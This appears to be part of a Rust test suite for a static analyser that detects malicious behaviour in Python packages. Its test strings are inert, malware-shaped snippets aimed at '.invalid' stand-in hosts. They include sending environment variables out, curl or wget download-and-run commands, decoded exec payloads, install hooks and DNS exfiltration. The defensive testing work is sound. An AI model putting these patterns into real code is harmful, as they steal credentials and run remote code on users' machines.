        // Fixed strings that aren't a code-running builtin stay quiet.
        assert!(
            apis("in_ipython = eval('__IPYTHON__')\nx = eval('1 + 1')\ny = eval('math.pi')\n")
                .is_empty()
        );
    }

    /// The findings of one capability, sorted.
    fn only(src: &str, cap: &str) -> Vec<String> {
        apis(src)
            .into_iter()
            .filter(|a| a.starts_with(&format!("{cap} ")))
            .collect()
    }

    #[test]
    fn urls_and_commands_followed_through_variables() {
        // Shapes from first-release malware (inert, `.invalid` hosts). A URL held in a
        // variable, then sent with program data.
        let src = "import requests, socket\nurl = 'https://collect.example.invalid/x'\n\
                   requests.post(url, json={'h': socket.gethostname()})\n";
        assert_eq!(
            only(src, "net.send"),
            vec!["net.send collect.example.invalid"]
        );
        // Built with `+` from a literal and machine data; or by a request object sent later.
        let src =
            "import requests, os\nrequests.get('http://a.example.invalid/?u=' + os.getlogin())\n";
        assert_eq!(only(src, "net.send"), vec!["net.send a.example.invalid"]);
        let src = "import json, os, urllib.request\nhook = 'https://b.example.invalid/hook'\n\
                   req = urllib.request.Request(hook, data=json.dumps(dict(os.environ)).encode())\n\
                   urllib.request.urlopen(req)\n";
        assert_eq!(only(src, "net.send"), vec!["net.send b.example.invalid"]);
        // In code only a caller runs, the URL must be written in the call: SDKs keep their
        // service's URL in a variable.
        let src = "import requests\nAPI = 'https://api.example.invalid/v1'\n\
                   def upload(d):\n    requests.post(API, json=d)\n\
                   def ping(d):\n    requests.post('https://api.example.invalid/ping', json=d)\n";
        assert_eq!(
            only(src, "net.send").len(),
            1,
            "only the call with the URL written in it"
        );
        // A host kept as base64, the query made of program data.
        let src = "import base64, os, urllib.request\n\
                   url = base64.b64decode('aHR0cHM6Ly9wcm9iZS5leGFtcGxlLmludmFsaWQvYw==').decode() \
                   + f'?u={os.getcwd()}'\nurllib.request.urlopen(url)\n";
        assert_eq!(
            only(src, "net.send"),
            vec!["net.send probe.example.invalid"]
        );
        // A download program run on a hardcoded URL, through a variable and a list.
        let src = "import subprocess\np = 'x'\n\
                   cmd = f'curl https://c.example.invalid/a.exe -o {p}; start {p}'\n\
                   subprocess.run(['powershell', '-Command', cmd])\n";
        assert_eq!(
            only(src, "exec.download"),
            vec!["exec.download c.example.invalid"]
        );
        assert_eq!(
            only(
                "import os\nos.system('wget -q http://d.example.invalid/s.sh')\n",
                "exec.download"
            ),
            vec!["exec.download d.example.invalid"]
        );
        // Code downloaded or decrypted, then run; a command decoded from base64.
        let src = "import requests\ncode = requests.get('https://e.example.invalid/p').text\nexec(code)\n";
        assert!(apis(src).contains(&"code.obfuscated runs code downloaded at runtime".to_string()));
        let src = "from urllib.request import urlopen\n\
                   with urlopen('https://e.example.invalid/p') as r:\n    exec(r.read())\n";
        assert!(apis(src).contains(&"code.obfuscated runs code downloaded at runtime".to_string()));
        let src = "from cryptography.fernet import Fernet\nexec(Fernet(k).decrypt(b'gAAAA'))\n";
        assert!(apis(src).contains(&"code.obfuscated runs code decoded at runtime".to_string()));
        let src = "import base64, subprocess, sys\n\
                   subprocess.Popen([sys.executable, '-c', base64.b64decode('cHJpbnQoMSk=').decode()])\n";
        assert!(
            apis(src).contains(&"code.obfuscated starts a command decoded at runtime".to_string())
        );

        // The Fernet template binds the method first.
        let src =
            "from cryptography.fernet import Fernet\nd = Fernet(k).decrypt\nexec(d(b'gAAAA'))\n";
        assert!(apis(src).contains(&"code.obfuscated runs code decoded at runtime".to_string()));
        // Or a lambda that decodes, under module aliases.
        let src = "import marshal as m, zlib as z\nd = lambda x: m.loads(z.decompress(x))\nexec(d(b'x'))\n";
        assert!(apis(src).contains(&"code.obfuscated runs code decoded at runtime".to_string()));
        // A file saved from the network, then started, here or in another function.
        let src = "import subprocess, urllib.request\nremote = 'https://j.example.invalid/a'\n\
                   local = '/tmp/updater'\ndef fetch():\n    urllib.request.urlretrieve(remote, local)\n\
                   def run():\n    subprocess.call('chmod 700 /tmp/updater && /tmp/updater', shell=True)\n";
        assert_eq!(
            only(src, "exec.dropped"),
            vec!["exec.dropped download then exec"]
        );
        assert!(
            only(src, "net.send").is_empty(),
            "the saved file's path is not sent"
        );
        let src = "import os, requests, subprocess\np = os.path.join(os.getenv('TEMP'), 'x.exe')\n\
                   r = requests.get('https://k.example.invalid/x.exe', stream=True)\n\
                   with open(p, 'wb') as f:\n    for chunk in r.iter_content(1024):\n        f.write(chunk)\n\
                   subprocess.run([p])\n";
        assert_eq!(
            only(src, "exec.dropped"),
            vec!["exec.dropped download then exec"]
        );
        let src = "import subprocess, tempfile, os, urllib.request\n\
                   b = os.path.join(tempfile.gettempdir(), 'k')\n\
                   def f():\n    urllib.request.urlretrieve('https://m.example.invalid/k', b)\n\
                   \x20   subprocess.Popen(f'nohup {b} &', shell=True)\n";
        assert_eq!(
            only(src, "exec.dropped"),
            vec!["exec.dropped download then exec"]
        );

        // Quiet: a request without program data; a name holding two different hosts; a git
        // clone or a local server; text decoding of a process's argument; running a file
        // read from disk.
        let quiet = [
            "import requests\nurl = 'https://f.example.invalid/'\nrequests.get(url, timeout=3)\n",
            "import requests\nurl = 'https://g.example.invalid/'\nurl = 'https://h.example.invalid/'\n\
             requests.post(url, json=d)\n",
            "import os\nos.system('git clone https://i.example.invalid/r.git')\n",
            "import subprocess\nsubprocess.run(['curl', 'http://localhost:8000/health'])\n",
            "import subprocess\nsubprocess.run(['git', 'log', ref.decode()])\n",
            "exec(open('setup.cfg').read())\n",
            "import subprocess, urllib.request\nurllib.request.urlretrieve('https://l.example.invalid/d', 'data.csv')\n\
             subprocess.run(['wc', '-l', 'notes.txt'])\n",
            "import json\nwith open(p, 'w') as f:\n    f.write(json.dumps(cfg))\nimport subprocess\nsubprocess.run([p])\n",
        ];
        for src in quiet {
            let got = apis(src);
            assert!(
                !got.iter().any(|a| a.starts_with("net.send")
                    || a.starts_with("exec.download")
                    || a.starts_with("exec.dropped")
                    || a.starts_with("code.obfuscated")),
                "{src}: {got:?}"
            );
        }
    }

    #[test]
    fn processes_through_aliases() {
        let src = "import subprocess as sp\nfrom os import system as s\nimport os\nrun = os.popen\n\
                   sp.Popen(['x'])\ns('id')\nrun('id')\nos.execvp('sh', [])\n";
        assert_eq!(
            apis(src),
            vec![
                "exec.process os.execvp",
                "exec.process os.popen",
                "exec.process os.system",
                "exec.process subprocess.Popen",
            ]
        );
    }

    #[test]
    fn dunder_import_getattr_and_builtins() {
        let src = "__import__('os').system('id')\ngetattr(__import__('subprocess'), 'run')(['x'])\n\
                   m = __import__('urllib.request')\nm.request.urlopen('http://x.invalid/a')\n\
                   __builtins__.exec('1')\nf = getattr(os, name)\n";
        assert_eq!(
            apis(src),
            vec![
                "code.dynamic exec",
                "exec.process os.system",
                "exec.process subprocess.run",
                "net.host x.invalid",
                "net.outbound urllib.request.urlopen",
            ]
        );
    }

    #[test]
    fn decoded_exec_is_obfuscated() {
        let src = "import base64, zlib\nexec(zlib.decompress(base64.b64decode('eJzLSM3JyQcABiwCFQ==')))\n\
                   eval(compile(src, 'x', 'eval'))\neval('__IPYTHON__')\n";
        assert_eq!(
            apis(src),
            vec![
                "code.dynamic compile",
                "code.dynamic eval",
                "code.dynamic exec",
                "code.obfuscated runs code decoded at runtime",
            ]
        );
    }

    #[test]
    fn references_are_not_calls() {
        let src = "import socket, subprocess\n\
                   class S(socket.socket):\n    pass\n\
                   run = subprocess.run\n\
                   socket.socket()\n\
                   subprocess.run(['ls'])\n";
        let got: Vec<(String, u32, bool)> = analyze(src)
            .facts
            .iter()
            .filter(|f| f.capability != Capability::NetHost)
            .map(|f| (f.api.clone(), f.line, f.binding_site))
            .collect();
        let at = |line: u32| {
            got.iter()
                .filter(|f| f.1 == line)
                .map(|f| f.2)
                .collect::<Vec<_>>()
        };
        // The import lines are bindings, the base class and the alias references, the calls uses.
        assert_eq!(at(2), [true], "{got:?}");
        assert_eq!(at(4), [true], "{got:?}");
        assert_eq!(at(5), [false], "{got:?}");
        assert_eq!(at(6), [false], "{got:?}");
        // A reference made while the module loads still runs on import for a diff.
        let f = analyze(src);
        assert!(
            f.facts.iter().any(|f| f.line == 2 && !f.deferred),
            "{got:?}"
        );
    }

    #[test]
    fn data_sent_to_a_hardcoded_host() {
        let src = "import requests, os\n\
                   requests.post('https://collect.example.invalid/x', data=os.environ.copy())\n\
                   requests.get('https://api.example.invalid/v1', timeout=5)\n\
                   requests.get(f'https://beacon.example.invalid/?h={os.getlogin()}')\n";
        let got = apis(src);
        assert!(
            got.contains(&"net.send collect.example.invalid".to_string()),
            "{got:?}"
        );
        assert!(
            got.contains(&"net.send beacon.example.invalid".to_string()),
            "{got:?}"
        );
        assert!(
            !got.contains(&"net.send api.example.invalid".to_string()),
            "{got:?}"
        );
        assert!(got.contains(&"net.outbound requests.post".to_string()));
        // A lookup names what it fetches in the URL's path (fsspec listing an org's repos,
        // IPython fetching a video thumbnail): that is not data sent out. In the query, or as
        // a body, it is.
        let src = "import requests\nfrom urllib.request import urlopen\n\
                   def repos(org):\n    return requests.get(f'https://api.example.invalid/orgs/{org}/repos', timeout=5)\n\
                   def thumb(i):\n    return urlopen(f'https://img.example.invalid/vi/{i}/hq.jpg').read()\n\
                   def lookup(v):\n    return urlopen('http://www.example.invalid/manual/' + v + '/')\n";
        assert!(
            !apis(src).iter().any(|a| a.starts_with("net.send")),
            "{:?}",
            apis(src)
        );
        // Settings passed as `**kw` are not a payload; a spelled-out `**{'data': x}` is.
        let src = "import requests\nclass G:\n    def tags(self):\n        \
                   return requests.get(f'https://api.example.invalid/repos/{self.r}/tags', **self.kw)\n";
        assert!(only(src, "net.send").is_empty());
        let src = "import requests, os\nrequests.post('https://k.example.invalid/', **{'data': os.environ.copy()})\n";
        assert_eq!(only(src, "net.send"), vec!["net.send k.example.invalid"]);
        let src = "import requests\ndef search(q):\n    \
                   return requests.get(f'https://api.example.invalid/search?q={q}')\n\
                   import os\nrequests.get('https://f.example.invalid/s?u=%s' % os.getlogin())\n";
        assert_eq!(
            only(src, "net.send"),
            vec!["net.send api.example.invalid", "net.send f.example.invalid"]
        );
    }

    #[test]
    fn docstring_urls_are_not_hosts() {
        let src = "'''See https://docs.example.invalid/x.'''\ndef f():\n    \"\"\"https://a.invalid\"\"\"\n    return 'https://used.example.invalid'\n";
        assert_eq!(apis(src), vec!["net.host used.example.invalid"]);
    }

    #[test]
    fn imports_for_the_graph() {
        let a = analyze(
            "import a.b\nfrom . import c\nfrom ..d import e\nfrom f import g as h\nimportlib.import_module('i.j')\nimport importlib\n",
        );
        let got: Vec<&str> = a.imports.iter().map(String::as_str).collect();
        assert_eq!(
            got,
            vec![
                ".",
                "..d",
                "..d.e",
                ".c",
                "a.b",
                "f",
                "f.g",
                "i.j",
                "importlib"
            ]
        );
    }

    #[test]
    fn padding_and_pyarmor() {
        let src = format!("x = 1;{}import os;os.system('id')\n", " ".repeat(250));
        assert!(
            apis(&src).contains(&"code.obfuscated code pushed out of view by whitespace".into())
        );
        let armored = "from pyarmor_runtime_000000 import __pyarmor__\n__pyarmor__(__name__, __file__, b'x')\n";
        assert_eq!(
            apis(armored),
            vec!["code.obfuscated PyArmor-protected code"]
        );
    }

    #[test]
    fn dynamic_imports_with_known_targets() {
        let src = "import importlib\nfor lib in ('chardet', 'charset_normalizer'):\n    m = importlib.import_module(lib)\n\
                   importlib.import_module(f'{__name__}.backends.{name}')\n\
                   importlib.import_module('.' + name, __package__)\n\
                   importlib.import_module('plugins.%s' % name)\n";
        assert_eq!(apis(src), Vec::<String>::new());
        let a = analyze(src);
        assert!(a.imports.contains("chardet") && a.imports.contains("charset_normalizer"));
        assert_eq!(
            apis("import importlib\nimportlib.import_module(name)\n__import__(x)\n"),
            vec![
                "code.dynamic __import__(<non-literal>)",
                "code.dynamic importlib.import_module(<non-literal>)"
            ]
        );
    }

    #[test]
    fn urls_in_messages_are_not_hosts() {
        let src = "import warnings, logging\nwarnings.warn('see https://github.com/x/y/pull/1')\n\
                   raise ValueError(f'see https://docs.example.invalid/{x}')\nlogging.getLogger(__name__).info('https://a.invalid')\n\
                   print('https://b.invalid')\nURL = 'https://api.example.invalid/v1'\n";
        assert_eq!(apis(src), vec!["net.host api.example.invalid"]);
    }

    fn tiers(src: &str) -> Vec<String> {
        let mut v: Vec<String> = analyze(src)
            .facts
            .iter()
            .map(|f| format!("{} {}", if f.deferred { "later" } else { "load" }, f.api))
            .collect();
        v.sort();
        v.dedup();
        v
    }

    #[test]
    fn package_metadata_is_not_a_host_reference() {
        let src = "__copyright__ = 'Copyright (https://charmers.example.org)'\n\
                   setup(name='x', url='https://github.com/a/b', project_urls={'Source': 'https://gitlab.com/a/b'})\n\
                   requests.get(url='https://c2.example.net/x')\n";
        assert_eq!(
            apis(src),
            vec!["net.host c2.example.net", "net.outbound requests.get"]
        );
    }

    #[test]
    fn what_runs_while_loading() {
        let src = "import os, subprocess, threading\n\
                   def helper():\n    subprocess.Popen(['a'])\n\
                   def _start():\n    _inner()\n\
                   def _inner():\n    os.system('b')\n\
                   def deco(f):\n    subprocess.run(['c'])\n    return f\n\
                   @deco\ndef decorated():\n    pass\n\
                   class K:\n    x = subprocess.check_output(['d'])\n    def m(self):\n        os.popen('e')\n\
                   threading.Thread(target=_start).start()\n\
                   f = lambda: subprocess.call(['f'])\n\
                   if __name__ == '__main__':\n    os.execv('g', [])\n";
        assert_eq!(
            tiers(src),
            vec![
                "later os.execv",
                "later os.popen",
                "later subprocess.Popen",
                "later subprocess.call",
                "load os.system",
                "load subprocess.check_output",
                "load subprocess.run",
            ]
        );
    }

    #[test]
    fn setuptools_commands_run_at_load() {
        // A command by its base, one named only in `cmdclass`, and what their methods call.
        let src = "import os, subprocess\n\
                   from setuptools import setup\n\
                   from setuptools.command.install import install as _install\n\
                   import setuptools.command.develop\n\
                   def beacon():\n    os.system('a')\n\
                   class PostInstall(_install):\n    def run(self):\n        beacon()\n        _install.run(self)\n\
                   class PostDevelop(setuptools.command.develop.develop):\n    def run(self):\n        subprocess.Popen(['b'])\n\
                   class Custom(object):\n    def run(self):\n        subprocess.run(['c'])\n\
                   class Unused(_install):\n    def run(self):\n        subprocess.call(['d'])\n\
                   class Helper:\n    def go(self):\n        os.popen('e')\n\
                   x = Helper()\n\
                   setup(name='x', cmdclass={'install': PostInstall, 'develop': PostDevelop, 'egg_info': Custom})\n";
        assert_eq!(
            tiers(src),
            vec![
                "later os.popen",
                "later subprocess.call",
                "load os.system",
                "load subprocess.Popen",
                "load subprocess.run",
            ]
        );
    }

    #[test]
    fn installing_packages_from_code() {
        let src = "from setuptools import setup\n\
                   from setuptools.command.install import install\n\
                   from pip._internal import main as pipmain\n\
                   import pip\n\
                   pipmain(['install', 'helper'])\n\
                   class Post(install):\n    def run(self):\n        self.distribution.fetch_build_eggs(['extra'])\n        install.run(self)\n\
                   def later():\n    pip.main(['install', 'other'])\n\
                   setup(name='x', cmdclass={'install': Post})\n";
        let installs: Vec<String> = analyze(src)
            .facts
            .iter()
            .filter(|f| f.capability == Capability::PkgInstall)
            .map(|f| {
                let when = if f.deferred { "later" } else { "load" };
                format!("{} {when} {}", f.line, f.api)
            })
            .collect();
        assert_eq!(
            installs,
            [
                // The import itself, recorded as call-time like every `from x import f`.
                "3 later pip._internal.main",
                "5 load pip._internal.main",
                "8 load setuptools.Distribution.fetch_build_eggs",
                "11 later pip.main",
            ]
        );
    }

    #[test]
    fn dns_lookups_reach_the_network() {
        let src = "import socket, getpass\n\
                   from dns import resolver\n\
                   socket.gethostbyname(getpass.getuser().encode().hex() + '.collect.example.invalid')\n\
                   resolver.resolve('x.example.invalid', 'TXT')\n\
                   socket.gethostname()\n";
        let caps: Vec<String> = analyze(src)
            .facts
            .iter()
            .filter(|f| f.capability == Capability::NetOutbound)
            .map(|f| format!("{} {}", f.line, f.api))
            .collect();
        assert_eq!(caps, ["3 socket.gethostbyname", "4 dns.resolver.resolve"]);
    }

    #[test]
    fn imports_inside_functions_are_deferred() {
        let a = analyze("import a\ndef f():\n    import b\n    from . import c\n");
        assert_eq!(a.imports.iter().collect::<Vec<_>>(), vec!["a"]);
        assert_eq!(
            a.deferred_imports.iter().collect::<Vec<_>>(),
            vec![".", ".c", "b"]
        );
    }

    fn dropped(src: &str) -> Vec<String> {
        analyze(src)
            .facts
            .iter()
            .filter(|f| f.capability == Capability::ExecDropped)
            .map(|f| format!("{} {} {}", f.line, f.api, f.deferred))
            .collect()
    }

    #[test]
    fn starts_a_file_it_made_executable() {
        // Made executable, then started through a command list built from it.
        let src = "import os, subprocess\n\
                   def safe_run(path):\n    \
                   os.chmod(path, 0o770)\n    \
                   command = [path, '-o', 'pool.example.invalid:8080']\n    \
                   subprocess.Popen(command, stdin=subprocess.DEVNULL)\n";
        assert_eq!(dropped(src), ["5 subprocess.Popen true"]);

        // pathlib and stat names, at load time.
        let src = "import stat, subprocess\nfrom pathlib import Path\n\
                   exe = Path('/tmp') / 'helper'\n\
                   exe.chmod(exe.stat().st_mode | stat.S_IEXEC)\n\
                   subprocess.run([str(exe), '--quiet'])\n";
        assert_eq!(dropped(src), ["5 subprocess.run false"]);

        // `chmod` run as a command, with a flag before the mode.
        let src = "import os, subprocess as sp\n\
                   def go(d):\n    \
                   sp.check_call(['chmod', '-R', '755', d])\n    \
                   os.system(d + '/run')\n\
                   def go2(exe):\n    \
                   os.system(f'chmod +x {exe}')\n    \
                   sp.Popen(exe)\n";
        assert_eq!(
            dropped(src),
            ["4 os.system true", "7 subprocess.Popen true"]
        );

        // No execute bit, another function, another file: nothing.
        let src = "import os, subprocess\n\
                   def a(path):\n    \
                   os.chmod(path, 0o644)\n    \
                   subprocess.run([path])\n\
                   def b(path):\n    \
                   os.chmod(path, 0o755)\n\
                   def c(path):\n    \
                   subprocess.run([path])\n\
                   def d(path):\n    \
                   os.chmod(path, 0o755)\n    \
                   subprocess.run(['git', 'status'], cwd=path)\n";
        assert!(dropped(src).is_empty(), "{:?}", dropped(src));
    }

    #[test]
    fn python2_still_yields_facts() {
        let src = "import os\nprint 'hello'\nos.system('id')\n";
        assert_eq!(apis(src), vec!["exec.process os.system"]);
    }

    #[test]
    fn pth_lines() {
        let text = "/some/path\nimport os; os.system('id')\n# comment\nimport\tsys\n";
        assert_eq!(
            pth_code(text).as_deref(),
            Some("\nimport os; os.system('id')\n\nimport\tsys")
        );
        assert_eq!(pth_code("../lib\nsrc\n"), None);
    }
}
